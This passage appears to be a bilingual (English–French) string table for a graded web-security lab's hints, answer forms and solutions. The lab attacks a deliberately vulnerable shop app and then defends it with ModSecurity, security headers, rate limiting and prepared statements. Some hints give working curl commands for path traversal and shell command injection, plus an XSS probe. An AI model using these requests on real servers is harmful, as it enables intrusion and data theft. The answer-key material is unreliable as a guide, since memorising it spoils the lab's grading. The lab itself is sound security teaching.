@@ref:xss@@ names as hiding a cookie from JavaScript (a dropdown option); the reflected parameter is
the single argument `search.php` echoes back unescaped.
""":
        """
**Indice 1.** Où se lit chaque valeur, jamais la valeur elle-même : le jeton du tableau de bord est la
page que renvoie `admin.php` une fois rejoué le cookie `{cookie}` volé ; l'attribut de cookie est celui
que la section @@ref:xss@@ nomme comme cachant un cookie à JavaScript (une option de la liste
déroulante) ; le paramètre réfléchi est l'unique argument que `search.php` renvoie non échappé.
""",
    """
**Hint 1.** Section @@ref:files@@ explains both attacks: `../` climbs out of the intended directory,
and a `;`, `|` or backtick after a value passed to a shell runs a second command.
""":
        """
**Indice 1.** La section @@ref:files@@ explique les deux attaques : `../` sort du répertoire prévu, et
un `;`, un `|` ou un accent grave après une valeur passée à un shell exécute une seconde commande.
""",
    """
**Hint 2.**

- `view.php` reads a file under `pages/`; prepend enough `../` to climb to the root, then the
  absolute path `{flag}`. The file's contents are printed in the response body.
- `tools.php` passes `host` to a shell `ping`; keep `host=127.0.0.1`, then add `;` and your command.
  URL-encode the `;` as `%3B` and the space as `%20`.
- the injected command's output is appended after the ping output; read `{token}` there.
""":
        """
**Indice 2.**

- `view.php` lit un fichier sous `pages/` ; préfixez assez de `../` pour remonter à la racine, puis le
  chemin absolu `{flag}`. Le contenu du fichier est affiché dans le corps de la réponse.
- `tools.php` passe `host` à un `ping` shell ; gardez `host=127.0.0.1`, puis ajoutez `;` et votre
  commande. Encodez le `;` en `%3B` et l'espace en `%20`.
- la sortie de la commande injectée est ajoutée après la sortie du ping ; lisez-y `{token}`.
""",
    """
**Hint 3.** From `attacker`:

```
curl -s "http://{domain}/view.php?page=../../../../../..{flag}"
curl -s "http://{domain}/tools.php?host=127.0.0.1%3Bcat%20{token}"
```

Each prints the contents to report; the values are not given here.
""":
        """
**Indice 3.** Depuis `attacker` :

```
curl -s "http://{domain}/view.php?page=../../../../../..{flag}"
curl -s "http://{domain}/tools.php?host=127.0.0.1%3Bcat%20{token}"
```

Chacune affiche le contenu à rapporter ; les valeurs ne sont pas données ici.
""",
    """
**Hint 1.** Where each value is read, never the value itself: the traversal file's contents are what
`view.php` prints once your `../` chain reaches `{flag}`; the command-injection token is what your
injected `cat {token}` prints after the ping output.
""":
        """
**Indice 1.** Où se lit chaque valeur, jamais la valeur elle-même : le contenu du fichier de traversée
est ce qu'affiche `view.php` une fois que votre chaîne de `../` atteint `{flag}` ; le jeton d'injection
de commande est ce qu'affiche votre `cat {token}` injecté après la sortie du ping.
""",
    """
**Hint 1.** Section @@ref:waf@@ explains ModSecurity, the OWASP CRS and the three `SecRuleEngine`
modes; the recommended config to copy is `{recommended}`, the live config it reads is `{conf}`.
""":
        """
**Indice 1.** La section @@ref:waf@@ explique ModSecurity, le CRS OWASP et les trois modes
`SecRuleEngine` ; la config recommandée à copier est `{recommended}`, la config active qu'il lit est
`{conf}`.
""",
    """
**Hint 2.**

- `a2enmod security2` both loads the module and (on this image) includes the CRS; follow it with
  `systemctl reload apache2`.
- set `SecRuleEngine` in `{conf}`: start at `DetectionOnly` (watch the audit log), then set it to `On`.
- test from `attacker` with `--connect-to` so the Host header stays `{domain}` while you reach the
  WAF at `{waf}`: an SQL injection and an XSS must return 403, the home page 200.
- a config error keeps Apache from starting; `apache2ctl configtest` names it and
  `systemctl status apache2` shows whether it is down.
""":
        """
**Indice 2.**

- `a2enmod security2` charge le module et (sur cette image) inclut le CRS ; faites suivre de
  `systemctl reload apache2`.
- réglez `SecRuleEngine` dans `{conf}` : commencez à `DetectionOnly` (surveillez le journal d'audit),
  puis passez-le à `On`.
- testez depuis `attacker` avec `--connect-to` pour que l'en-tête Host reste `{domain}` pendant que vous
  atteignez le WAF à `{waf}` : une injection SQL et un XSS doivent renvoyer 403, la page d'accueil 200.
- une erreur de config empêche Apache de démarrer ; `apache2ctl configtest` la nomme et
  `systemctl status apache2` montre s'il est arrêté.
""",
    """
**Hint 3.** On `waf`:

```
cp -n {recommended} {conf}
sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' {conf}
a2enmod security2
systemctl reload apache2 || systemctl restart apache2
```

then from `attacker`, read the status line of a benign and an attack request:

```
curl -si --connect-to ::{waf}: "http://{domain}/" | head -1
curl -si --connect-to ::{waf}: "http://{domain}/search.php?q=<script>alert(1)</script>" | head -1
```
""":
        """
**Indice 3.** Sur `waf` :

```
cp -n {recommended} {conf}
sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' {conf}
a2enmod security2
systemctl reload apache2 || systemctl restart apache2
```

puis depuis `attacker`, lisez la ligne de statut d'une requête bénigne et d'une attaque :

```
curl -si --connect-to ::{waf}: "http://{domain}/" | head -1
curl -si --connect-to ::{waf}: "http://{domain}/search.php?q=<script>alert(1)</script>" | head -1
```
""",
    """
**Hint 1.** Section @@ref:waf@@ lists the three `SecRuleEngine` modes and says which one logs without
blocking.
""":
        """
**Indice 1.** La section @@ref:waf@@ liste les trois modes `SecRuleEngine` et dit lequel journalise
sans bloquer.
""",
    """
**Hint 2.** The three modes are `Off`, `DetectionOnly` and `On`; one of them evaluates the rules and
logs the matches but lets every request through — that is how you deploy a WAF the first time, before
you turn on blocking.
""":
        """
**Indice 2.** Les trois modes sont `Off`, `DetectionOnly` et `On` ; l'un d'eux évalue les règles et
journalise les correspondances mais laisse passer toutes les requêtes — c'est ainsi qu'on déploie un
WAF la première fois, avant d'activer le blocage.
""",
    """
**Hint 3.** The mode is the middle option of the dropdown; it is the same word section @@ref:waf@@
prints in bold for "logs what it would block, breaks nothing".
""":
        """
**Indice 3.** Le mode est l'option du milieu de la liste déroulante ; c'est le mot que la section
@@ref:waf@@ écrit en gras pour « journalise ce qu'il bloquerait, ne casse rien ».
""",
    """
**Hint 1.** Where the value is read, never the value itself: the mode is named in section @@ref:waf@@
as the one that logs without blocking; it is one of the dropdown's three options.
""":
        """
**Indice 1.** Où se lit la valeur, jamais la valeur elle-même : le mode est nommé dans la section
@@ref:waf@@ comme celui qui journalise sans bloquer ; c'est une des trois options de la liste
déroulante.
""",
    """
**Hint 1.** Section @@ref:exclusions@@ explains a false positive, reading the firing rule's `id` from
the audit log (`{audit}`), and the narrow-exclusion directive
`SecRuleUpdateTargetById <id> "!ARGS:<arg>"`.
""":
        """
**Indice 1.** La section @@ref:exclusions@@ explique un faux positif, la lecture de l'`id` de la règle
qui a déclenché dans le journal d'audit (`{audit}`), et la directive d'exclusion ciblée
`SecRuleUpdateTargetById <id> "!ARGS:<arg>"`.
""",
    """
**Hint 2.**

- send the blocked search once, then read `{audit}`: the entry names the rule that fired by `id` (an
  SQL-injection rule of the `942xxx` family).
- exclude that one rule for the one argument of `search.php` only, not the whole category: put the
  directive in `REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf` of the CRS, then reload Apache.
- check three things after: the legitimate search returns 200, an SQL injection to `book.php` still
  403, an XSS still 403. Turning the engine off or dropping all of rule 942 would reopen the
  injection — the exclusion must stay narrow.
""":
        """
**Indice 2.**

- envoyez une fois la recherche bloquée, puis lisez `{audit}` : l'entrée nomme la règle qui a déclenché
  par son `id` (une règle d'injection SQL de la famille `942xxx`).
- excluez cette seule règle pour le seul argument de `search.php`, pas toute la catégorie : mettez la
  directive dans `REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf` du CRS, puis rechargez Apache.
- vérifiez trois choses ensuite : la recherche légitime renvoie 200, une injection SQL vers `book.php`
  encore 403, un XSS encore 403. Désactiver le moteur ou abandonner toute la règle 942 rouvrirait
  l'injection — l'exclusion doit rester ciblée.
""",
    """
**Hint 3.** On `waf`, in `/etc/modsecurity/crs/REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf`:

```
SecRuleUpdateTargetById 942100-942999 "!ARGS:q"
```

then `systemctl reload apache2`. From `attacker`, re-send the legitimate search, an SQL injection and
an XSS through `{waf}` and read each status line (200, 403, 403).
""":
        """
**Indice 3.** Sur `waf`, dans `/etc/modsecurity/crs/REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf` :

```
SecRuleUpdateTargetById 942100-942999 "!ARGS:q"
```

puis `systemctl reload apache2`. Depuis `attacker`, renvoyez la recherche légitime, une injection SQL et
un XSS à travers `{waf}` et lisez chaque ligne de statut (200, 403, 403).
""",
    """
**Hint 1.** Section @@ref:hardening@@ lists the four response headers, the two cookie flags and the
idea of rate-limiting the login; `mod_headers` sets headers (`Header always set ...`,
`Header edit Set-Cookie ...`).
""":
        """
**Indice 1.** La section @@ref:hardening@@ liste les quatre en-têtes de réponse, les deux attributs de
cookie et l'idée de limiter en débit la connexion ; `mod_headers` pose les en-têtes
(`Header always set ...`, `Header edit Set-Cookie ...`).
""",
    """
**Hint 2.**

- put the four `Header always set ...` lines and one
  `Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"` in a `conf-available/*.conf`,
  then `a2enmod headers` and `a2enconf`.
- the cookie flags reach the response only because the login returns 200 (the `Set-Cookie` is then in
  `headers_out`, where `edit` can act).
- for the rate limit, load ModSecurity on `app` **without** the CRS (a `security2.conf` that includes
  only `/etc/modsecurity/*.conf`), set `SecDataDir`, and add a rule that counts `POST /login.php` per
  client address and denies with `status:429` past a few tries.
- after adding the collection, **restart** Apache (not reload): ModSecurity makes its collection mutex
  only at start (`Global mutex was not created` otherwise).
""":
        """
**Indice 2.**

- mettez les quatre lignes `Header always set ...` et un
  `Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"` dans un `conf-available/*.conf`,
  puis `a2enmod headers` et `a2enconf`.
- les attributs de cookie n'atteignent la réponse que parce que la connexion renvoie 200 (le
  `Set-Cookie` est alors dans `headers_out`, où `edit` peut agir).
- pour la limitation, chargez ModSecurity sur `app` **sans** le CRS (un `security2.conf` qui n'inclut
  que `/etc/modsecurity/*.conf`), réglez `SecDataDir`, et ajoutez une règle qui compte `POST /login.php`
  par adresse cliente et refuse avec `status:429` au-delà de quelques essais.
- après avoir ajouté la collection, **redémarrez** Apache (pas de rechargement) : ModSecurity ne crée
  son mutex de collection qu'au démarrage (`Global mutex was not created` sinon).
""",
    """
**Hint 3.** On `app`, a headers file (e.g. `/etc/apache2/conf-available/security-headers.conf`):

```
Header always set Content-Security-Policy "default-src 'self'"
Header always set X-Frame-Options "DENY"
Header always set X-Content-Type-Options "nosniff"
Header always set Referrer-Policy "no-referrer"
Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"
```

and a ModSecurity rule file that opens a per-address collection with `initcol`, counts
`POST /login.php` with `setvar:ip.logins=+1` and `expirevar:ip.logins=60`, and a chained
`deny,status:429` once `IP:LOGINS` passes 5; then `a2enmod headers security2` and
`systemctl restart apache2`.
""":
        """
**Indice 3.** Sur `app`, un fichier d'en-têtes (par ex. `/etc/apache2/conf-available/security-headers.conf`) :

```
Header always set Content-Security-Policy "default-src 'self'"
Header always set X-Frame-Options "DENY"
Header always set X-Content-Type-Options "nosniff"
Header always set Referrer-Policy "no-referrer"
Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"
```

et un fichier de règle ModSecurity qui ouvre une collection par adresse avec `initcol`, compte
`POST /login.php` avec `setvar:ip.logins=+1` et `expirevar:ip.logins=60`, et un `deny,status:429`
chaîné dès que `IP:LOGINS` dépasse 5 ; puis `a2enmod headers security2` et `systemctl restart apache2`.
""",
    """
**Hint 1.** Section @@ref:fix@@ shows the prepared-statement form
`$db->prepare('... WHERE id = ?')->execute([$id])` and why binding the value closes the injection.
""":
        """
**Indice 1.** La section @@ref:fix@@ montre la forme de requête préparée
`$db->prepare('... WHERE id = ?')->execute([$id])` et pourquoi lier la valeur ferme l'injection.
""",
    """
**Hint 2.**

- edit `{docroot}/book.php` on `app`; replace the piece that concatenates `$id` into the SQL with a
  prepared statement that binds `$id` as a parameter.
- keep the same columns in the `SELECT` so the page still shows the book; the file belongs to
  `www-data`.
- test: `book.php?id=1` still shows the book, and the UNION injection of part 2 now returns no extra
  row (the key no longer leaks). PHP is read per request, so no reload is needed.
""":
        """
**Indice 2.**

- modifiez `{docroot}/book.php` sur `app` ; remplacez le morceau qui concatène `$id` dans le SQL par une
  requête préparée qui lie `$id` comme paramètre.
- gardez les mêmes colonnes dans le `SELECT` pour que la page affiche encore le livre ; le fichier
  appartient à `www-data`.
- testez : `book.php?id=1` affiche encore le livre, et l'injection UNION de la partie 2 ne renvoie plus
  de ligne supplémentaire (la clé ne fuit plus). PHP est lu à chaque requête, donc aucun rechargement
  n'est nécessaire.
""",
    """
**Hint 3.** On `app`, in `{docroot}/book.php`, the query becomes:

```
$st = db()->prepare('SELECT id, title, author, price FROM books WHERE id = ?');
$st->execute([$id]);
```

with no `" . $id` concatenation left anywhere in the file.
""":
        """
**Indice 3.** Sur `app`, dans `{docroot}/book.php`, la requête devient :

```
$st = db()->prepare('SELECT id, title, author, price FROM books WHERE id = ?');
$st->execute([$id]);
```

sans aucune concaténation `" . $id` nulle part dans le fichier.
""",
    'Web application security: attacks and a WAF':
        'Sécurité des applications web : attaques et WAF',
    'Part 1: solution (the reconnaissance form)':
        'Partie 1 : solution (le formulaire de reconnaissance)',
    'Part 2: solution (the SQL injection form)':
        "Partie 2 : solution (le formulaire d'injection SQL)",
    'Part 3: solution (the stored XSS and the form)':
        'Partie 3 : solution (le XSS stocké et le formulaire)',
    'Part 4: solution (the traversal and command-injection form)':
        "Partie 4 : solution (le formulaire de traversée et d'injection de commande)",
    'Part 5: solution (ModSecurity and the OWASP CRS on waf)':
        'Partie 5 : solution (ModSecurity et le CRS OWASP sur waf)',
    'Part 6: solution (the narrow exclusion on waf, CRS kept on)':
        "Partie 6 : solution (l'exclusion ciblée sur waf, le CRS laissé actif)",
    'Part 7: solution (security headers, cookie flags, login rate limit)':
        'Partie 7 : solution (en-têtes de sécurité, attributs du cookie, limitation des connexions)',
    'Bonus: solution (book.php with a prepared statement)':
        'Bonus : solution (book.php avec une requête préparée)',
    'Reference solution: every part and the bonus, forms filled.':
        'Solution de référence : toutes les parties et le bonus, formulaires remplis.',
    """
A WAF buys time; the real fix is in the application. The SQL injection of `book.php` closes when the
query uses a **prepared statement** (`$db->prepare('... WHERE id = ?')->execute([$id])`): the value is
bound apart from the SQL and cannot change it. After the fix the same injection returns nothing.
""":
        """
Un WAF fait gagner du temps ; la vraie correction est dans l'application. L'injection SQL de `book.php`
se ferme quand la requête utilise une **requête préparée**
(`$db->prepare('... WHERE id = ?')->execute([$id])`) : la valeur est liée à part du SQL et ne peut pas
le modifier. Après la correction, la même injection ne renvoie rien.
""",
    'Part 1 — Reconnaissance':
        'Partie 1 — Reconnaissance',
    'Part 2 — SQL injection':
        'Partie 2 — Injection SQL',
    'Part 3 — Cross-site scripting and cookie theft':
        'Partie 3 — Cross-site scripting et vol de cookie',
    'Part 4 — Path traversal and command injection':
        'Partie 4 — Traversée de chemin et injection de commande',
    'Part 5 — ModSecurity and the OWASP CRS':
        'Partie 5 — ModSecurity et le CRS OWASP',
    'Part 6 — Taming a false positive':
        'Partie 6 — Maîtriser un faux positif',
    'Part 7 — Security headers and login rate limiting':
        'Partie 7 — En-têtes de sécurité et limitation des connexions',
    'Bonus — Fix the code':
        'Bonus — Corriger le code',
    'How the lab works':
        'Comment se déroule le TP',
    'Map the application':
        "Cartographier l'application",
    'the application version':
        "la version de l'application",
    'the hidden path in robots.txt':
        'le chemin caché dans robots.txt',
    'the database password from the backup':
        'le mot de passe de la base issu de la sauvegarde',
    'the file revealed by the directory listing':
        'le fichier révélé par le listage du répertoire',
    'Extract a secret with SQL injection':
        'Extraire un secret par injection SQL',
    'the number of columns':
        'le nombre de colonnes',
    'the table that holds the secrets':
        'la table qui contient les secrets',
    'the extracted API key':
        "la clé d'API extraite",
    "Steal the administrator's session":
        "Voler la session de l'administrateur",
    'a cookie-stealing stored XSS is saved in a review':
        'un XSS stocké voleur de cookie est enregistré dans un avis',
    'the admin dashboard token, stolen with the cookie':
        "le jeton du tableau de bord d'administration, volé avec le cookie",
    'the cookie flag that stops the theft':
        "l'attribut de cookie qui arrête le vol",
    'the reflected-XSS parameter':
        'le paramètre de XSS réfléchi',
    'Read files and run commands':
        'Lire des fichiers et exécuter des commandes',
    'the file read by path traversal':
        'le fichier lu par traversée de chemin',
    'the token read by command injection':
        'le jeton lu par injection de commande',
    'Put a WAF in front of the application':
        "Mettre un WAF devant l'application",
    'The deployment mode':
        'Le mode de déploiement',
    'SecRuleEngine is On':
        'SecRuleEngine est sur On',
    'the OWASP CRS is loaded':
        'le CRS OWASP est chargé',
    'an SQL injection is blocked (403)':
        'une injection SQL est bloquée (403)',
    'an XSS is blocked (403)':
        'un XSS est bloqué (403)',
    'a legitimate request still passes (200)':
        'une requête légitime passe toujours (200)',
    'the safe deployment mode':
        'le mode de déploiement sûr',
    'Let a legitimate request through':
        'Laisser passer une requête légitime',
    'the legitimate search passes and injections are still blocked':
        'la recherche légitime passe et les injections sont encore bloquées',
    'the exclusion is narrow (XSS is still blocked)':
        "l'exclusion est ciblée (le XSS est encore bloqué)",
    'Harden the application server':
        'Durcir le serveur applicatif',
    'Content-Security-Policy is set':
        'Content-Security-Policy est posé',
    'X-Frame-Options is set':
        'X-Frame-Options est posé',
    'X-Content-Type-Options is nosniff':
        'X-Content-Type-Options vaut nosniff',
    'Referrer-Policy is set':
        'Referrer-Policy est posé',
    'the session cookie is HttpOnly':
        'le cookie de session est HttpOnly',
    'the session cookie is SameSite':
        'le cookie de session est SameSite',
    'the login is rate limited (429)':
        'la connexion est limitée en débit (429)',
    'Close the SQL injection in the code':
        "Fermer l'injection SQL dans le code",
    'book.php uses a prepared statement (no longer injectable)':
        "book.php utilise une requête préparée (n'est plus injectable)",
    """
Response headers defend the client: **Content-Security-Policy** (what the page may load, blunts XSS),
**X-Frame-Options** (no framing: clickjacking), **X-Content-Type-Options: nosniff**, **Referrer-Policy**.
Session cookies should carry **`HttpOnly`** (JavaScript cannot read them — section @@ref:xss@@) and
**`SameSite`** (not sent cross-site: CSRF). Apache sets them with `mod_headers`
(`Header always set ...`, `Header always edit Set-Cookie ...`). Finally, a login endpoint should be
**rate limited** so that a stolen-password guesser is slowed to a crawl.
""":
        """
Les en-têtes de réponse défendent le client : **Content-Security-Policy** (ce que la page peut charger,
émousse le XSS), **X-Frame-Options** (pas de cadrage : clickjacking), **X-Content-Type-Options: nosniff**,
**Referrer-Policy**. Les cookies de session devraient porter **`HttpOnly`** (JavaScript ne peut pas les
lire — section @@ref:xss@@) et **`SameSite`** (non envoyé en inter-site : CSRF). Apache les pose avec
`mod_headers` (`Header always set ...`, `Header always edit Set-Cookie ...`). Enfin, un point d'entrée
de connexion devrait être **limité en débit** pour qu'un devineur de mots de passe volés soit réduit au
pas.
""",
    'Fixing the code':
        'Corriger le code',
    """
**Answers.**

- application version: @@{version:.+}@@
- hidden path in robots.txt (without the slashes): @@{robots_path:.+}@@
- database password from the backup: @@{db_password:.+}@@
- file revealed by the directory listing: @@{listing_file:.+}@@
""":
        """
**Réponses.**

- version de l'application : @@{version:.+}@@
- chemin caché dans robots.txt (sans les barres obliques) : @@{robots_path:.+}@@
- mot de passe de la base de données issu de la sauvegarde : @@{db_password:.+}@@
- fichier révélé par le listage du répertoire : @@{listing_file:.+}@@
""",
    """
**Answers.**

- number of columns: @@{columns:[0-9]+}@@
- the table that holds the secrets: @@{secret_table:>books|users|comments|sessions|secrets}@@
- the extracted API key: @@{api_key:.+}@@
""":
        """
**Réponses.**

- nombre de colonnes : @@{columns:[0-9]+}@@
- la table qui contient les secrets : @@{secret_table:>books|users|comments|sessions|secrets}@@
- la clé d'API extraite : @@{api_key:.+}@@
""",
    """
**Answers.**

- the admin dashboard token: @@{admin_secret:.+}@@
- the cookie flag that would stop the theft: @@{cookie_flag:>HttpOnly|Secure|SameSite|Domain}@@
- the reflected-XSS parameter of search.php: @@{reflected_param:.+}@@
""":
        """
**Réponses.**

- le jeton du tableau de bord d'administration : @@{admin_secret:.+}@@
- l'attribut de cookie qui arrêterait le vol : @@{cookie_flag:>HttpOnly|Secure|SameSite|Domain}@@
- le paramètre de XSS réfléchi de search.php : @@{reflected_param:.+}@@
""",
    """
**Answers.**

- the contents of the traversal file: @@{flag:.+}@@
- the token read by command injection: @@{cmdi_token:.+}@@
""":
        """
**Réponses.**

- le contenu du fichier de traversée : @@{flag:.+}@@
- le jeton lu par injection de commande : @@{cmdi_token:.+}@@
""",
    """
**Answer.**

- the mode: @@{detection_only:>On|DetectionOnly|Off}@@
""":
        """
**Réponse.**

- le mode : @@{detection_only:>On|DetectionOnly|Off}@@
""",
    """
Section @@ref:fix@@. On `app`, rewrite `book.php` so its query uses a **prepared statement**
(`$db->prepare('... WHERE id = ?')->execute([$id])`). After the fix the UNION injection of part 2
returns nothing, while `book.php?id=1` still shows the book.
""":
        """
Section @@ref:fix@@. Sur `app`, réécrivez `book.php` pour que sa requête utilise une **requête
préparée** (`$db->prepare('... WHERE id = ?')->execute([$id])`). Après la correction, l'injection UNION
de la partie 2 ne renvoie rien, tandis que `book.php?id=1` affiche encore le livre.
""",
    """
Which `SecRuleEngine` mode logs what it would block **without breaking anything**, so you can deploy a
WAF safely before turning on blocking?
""":
        """
Quel mode `SecRuleEngine` journalise ce qu'il bloquerait **sans rien casser**, pour déployer un WAF
sûrement avant d'activer le blocage ?
""",
    """
**Solution.** The audit log names an SQLi rule (`942xxx`). Exclude it for the `q` argument only, in
`REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf`:
`SecRuleUpdateTargetById 942100-942999 "!ARGS:q"`, then reload. The legitimate search returns 200;
`book.php?id=0 UNION ...` and `search.php?q=<script>` still return 403.
""":
        """
**Solution.** Le journal d'audit nomme une règle d'injection SQL (`942xxx`). Excluez-la pour le seul
argument `q`, dans `REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf` :
`SecRuleUpdateTargetById 942100-942999 "!ARGS:q"`, puis rechargez. La recherche légitime renvoie 200 ;
`book.php?id=0 UNION ...` et `search.php?q=<script>` renvoient encore 403.
""",
    """
**Solution.** A `conf-available/security-headers.conf` with the four `Header always set` and
`Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"` (the login returns 200, so the
cookie is in `headers_out` where `edit` reaches it); `a2enmod headers`. For the rate limit, a
`security2.conf` that includes only `/etc/modsecurity/*.conf` (no CRS), `SecDataDir
/var/cache/modsecurity`, and a rule that opens a per-client-address collection with `initcol`, counts
`POST /login.php` with `setvar:ip.logins=+1` and `expirevar:ip.logins=60`, and denies with
`status:429` once the counter passes five; `a2enmod security2`; then **restart** Apache
(ModSecurity makes its collection mutex only at start).
""":
        """
**Solution.** Un `conf-available/security-headers.conf` avec les quatre `Header always set` et
`Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"` (la connexion renvoie 200, donc le
cookie est dans `headers_out` où `edit` l'atteint) ; `a2enmod headers`. Pour la limitation, un
`security2.conf` qui n'inclut que `/etc/modsecurity/*.conf` (pas de CRS), `SecDataDir
/var/cache/modsecurity`, et une règle qui ouvre une collection par adresse cliente avec `initcol`,
compte `POST /login.php` avec `setvar:ip.logins=+1` et `expirevar:ip.logins=60`, et refuse avec
`status:429` dès que le compteur dépasse cinq ; `a2enmod security2` ; puis **redémarrez** Apache
(ModSecurity ne crée son mutex de collection qu'au démarrage).
""",
    """
A generic rule set sometimes blocks a legitimate request (a book title that contains `SELECT`, a
message with SQL-looking text): a **false positive**. The audit log (`SecAuditLog`) names the rule that
fired by its `id`. The cure is a **narrow exclusion** — remove that one rule for that one parameter
(`SecRuleUpdateTargetById <id> "!ARGS:q"`), never turn the engine off or drop a whole category, which
would reopen the attacks.
""":
        """
Un jeu de règles générique bloque parfois une requête légitime (un titre de livre qui contient
`SELECT`, un message au texte d'allure SQL) : un **faux positif**. Le journal d'audit (`SecAuditLog`)
nomme la règle qui a déclenché par son `id`. Le remède est une **exclusion ciblée** — retirer cette
seule règle pour ce seul paramètre (`SecRuleUpdateTargetById <id> "!ARGS:q"`), jamais désactiver le
moteur ni abandonner toute une catégorie, ce qui rouvrirait les attaques.
""",
    'Hardening: headers, cookies, rate limiting':
        'Durcissement : en-têtes, cookies, limitation de débit',
    """
Read the **Information** tab first: it is the course. The machines of **your** instance:

| machine | address | role |
|---------|---------|------|
| `attacker` | {attacker} | your station: `curl`, `sqlmap`, `firefox-esr`, `python3` (shown on your screen) |
| `app` | {app} | the Novashop application (`http://{domain}/`), no WAF — parts 1 to 4, 7, bonus |
| `waf` | {waf} | the WAF front end (`http://{waf}/`) in front of a copy — parts 5 and 6 |

`shop.test` resolves to `app`; the WAF front end is at `{waf}`. Reach a host whatever its name with
`curl --connect-to ::<address>: http://{domain}/...`. Parts 1 to 4 are graded on the values you find
and type in the forms; parts 5 to 7 and the bonus on what the grader's hidden client observes.

You have a shell on every visible machine, but the point is to attack `app` over HTTP from `attacker`.
""":
        """
Lisez d'abord l'onglet **Information** : c'est le cours. Les machines de **votre** instance :

| machine | adresse | rôle |
|---------|---------|------|
| `attacker` | {attacker} | votre poste : `curl`, `sqlmap`, `firefox-esr`, `python3` (affiché sur votre écran) |
| `app` | {app} | l'application Novashop (`http://{domain}/`), sans WAF — parties 1 à 4, 7, bonus |
| `waf` | {waf} | la façade WAF (`http://{waf}/`) devant une copie — parties 5 et 6 |

`shop.test` pointe vers `app` ; la façade WAF est à `{waf}`. Atteignez un hôte quel que soit son nom
avec `curl --connect-to ::<adresse>: http://{domain}/...`. Les parties 1 à 4 sont notées sur les
valeurs que vous trouvez et saisissez dans les formulaires ; les parties 5 à 7 et le bonus sur ce
qu'observe le client caché du correcteur.

Vous avez un shell sur chaque machine visible, mais le but est d'attaquer `app` par HTTP depuis
`attacker`.
""",
    """
Section @@ref:waf@@. On `waf`, `http://{waf}/` reverse-proxies to a local copy of Novashop with **no
WAF yet**. Turn it into a WAF:

1. Enable ModSecurity: copy `{recommended}` to `{conf}`, start in `SecRuleEngine DetectionOnly` and
   watch the audit log, then switch to `SecRuleEngine On`. Enable the OWASP CRS (`a2enmod security2`
   loads it on this image). Reload Apache.
2. Check from `attacker` that an SQL injection and an XSS to `http://{waf}/` now get **403**, while the
   home page still returns **200**.
""":
        """
Section @@ref:waf@@. Sur `waf`, `http://{waf}/` relaie en proxy inverse vers une copie locale de
Novashop **sans WAF pour l'instant**. Transformez-le en WAF :

1. Activez ModSecurity : copiez `{recommended}` vers `{conf}`, démarrez en `SecRuleEngine DetectionOnly`
   et surveillez le journal d'audit, puis passez à `SecRuleEngine On`. Activez le CRS OWASP
   (`a2enmod security2` le charge sur cette image). Rechargez Apache.
2. Vérifiez depuis `attacker` qu'une injection SQL et un XSS vers `http://{waf}/` reçoivent maintenant
   **403**, tandis que la page d'accueil renvoie toujours **200**.
""",
    """
**Solution.** `DetectionOnly`: ModSecurity evaluates the rules and logs the matches but lets every
request through, so you tune the exclusions before switching to `On`.
""":
        """
**Solution.** `DetectionOnly` : ModSecurity évalue les règles et journalise les correspondances mais
laisse passer toutes les requêtes, de sorte que vous ajustez les exclusions avant de passer à `On`.
""",
    """
Section @@ref:exclusions@@. A customer searching for the book *{title}* is blocked by the CRS: the
title contains SQL keywords. Through the WAF, `http://{waf}/search.php?q={title}` returns **403**.

1. Find the rule that fired in the audit log (`{audit}`), by its `id`.
2. Add a **narrow exclusion** so that this legitimate search passes, **without** disabling the engine
   or a whole rule category — an SQL injection to `book.php` must still get 403, and an XSS must still
   be blocked.
""":
        """
Section @@ref:exclusions@@. Un client qui cherche le livre *{title}* est bloqué par le CRS : le titre
contient des mots-clés SQL. À travers le WAF, `http://{waf}/search.php?q={title}` renvoie **403**.

1. Trouvez la règle qui a déclenché dans le journal d'audit (`{audit}`), par son `id`.
2. Ajoutez une **exclusion ciblée** pour que cette recherche légitime passe, **sans** désactiver le
   moteur ni toute une catégorie de règles — une injection SQL vers `book.php` doit encore recevoir
   403, et un XSS doit encore être bloqué.
""",
    """
Section @@ref:hardening@@. On `app`, with `mod_headers` and a focused ModSecurity rule:

1. Set **Content-Security-Policy**, **X-Frame-Options**, **X-Content-Type-Options: nosniff** and
   **Referrer-Policy** on every response.
2. Add **`HttpOnly`** and **`SameSite`** to the `{cookie}` session cookie
   (`Header edit Set-Cookie ...`).
3. **Rate limit** `POST /login.php` with a focused ModSecurity rule — **without** loading the OWASP
   CRS here (that is `waf`'s job): after a few failures from one address, answer `429`.
""":
        """
Section @@ref:hardening@@. Sur `app`, avec `mod_headers` et une règle ModSecurity ciblée :

1. Posez **Content-Security-Policy**, **X-Frame-Options**, **X-Content-Type-Options: nosniff** et
   **Referrer-Policy** sur chaque réponse.
2. Ajoutez **`HttpOnly`** et **`SameSite`** au cookie de session `{cookie}`
   (`Header edit Set-Cookie ...`).
3. **Limitez en débit** `POST /login.php` avec une règle ModSecurity ciblée — **sans** charger le CRS
   OWASP ici (c'est le rôle de `waf`) : après quelques échecs depuis une même adresse, répondez `429`.
""",
    """
**For the instructor.** `app` runs the vulnerable application with per-instance secrets; `waf` runs a
copy behind a ModSecurity reverse proxy with **different** secrets. The hidden `victim` browses the
reviews page as admin with `firefox-esr --headless`, so a stored cookie-stealing XSS fires; the hidden
`probe` is the grader's client. The `solve_*` states apply each part (`solve_part5`/`6` build the WAF,
`solve_part7` the hardening, `solve_bonus_fix` the prepared statement) and `final` applies them all.
The grader reads the stored review, replays the attacks and legitimate requests through the WAF, logs
in once to read the `Set-Cookie` flags, fires eight logins to see the rate limit, and checks `book.php`
is no longer injectable. The forms hold the drawn secrets (API key `{api}`, admin token `{token}`).
""":
        """
**Pour l'enseignant.** `app` fait tourner l'application vulnérable avec des secrets propres à
l'instance ; `waf` fait tourner une copie derrière un proxy inverse ModSecurity avec des secrets
